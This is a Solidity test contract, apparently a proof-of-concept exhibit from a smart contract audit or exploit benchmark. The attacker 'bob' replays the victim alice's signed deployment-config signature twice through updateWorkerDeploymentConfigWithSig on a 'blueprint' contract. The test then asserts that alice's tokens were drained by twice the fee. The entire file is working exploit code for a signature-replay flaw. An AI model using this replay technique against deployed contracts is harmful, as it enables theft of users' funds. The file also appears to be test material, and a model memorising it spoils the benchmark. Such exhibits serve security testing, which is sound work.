// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_268_L10_r1 is ExhibitHarness {
    address internal alice;
    address internal bob;
    address internal worker;
    bytes32 internal proj;
    bytes32 internal req;
    string internal updatedConfig;
    bytes internal sig;
    uint256 internal cost;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);
        worker = address(0x1234);
        updatedConfig = "updated-config";
        cost = 100e18;

        _setupPayment();
        _setupAgent();
        _register();
        _attack();
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), cost);
    }

    function _setupAgent() private {
        mockToken.mint(alice, cost * 10);

        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        proj = keccak256("alice-project");

        vm.prank(alice);
        req = blueprint.createAgentWithToken(
            proj, "proposal", address(0), "server", address(mockToken)
        );

        vm.prank(worker);
        blueprint.submitDeploymentRequest(proj, req);

        bytes32 digest =
            blueprint.getRequestDeploymentDigest(proj, updatedConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _register() private {
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
    }

    function _attack() private {
        uint256 beforeBal = mockToken.balanceOf(alice);

        vm.startPrank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, updatedConfig, sig
        );
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, updatedConfig, sig
        );
        vm.stopPrank();

        uint256 afterBal = mockToken.balanceOf(alice);
        assertEq(beforeBal - afterBal, cost * 2, "replay did not drain victim");
    }
}
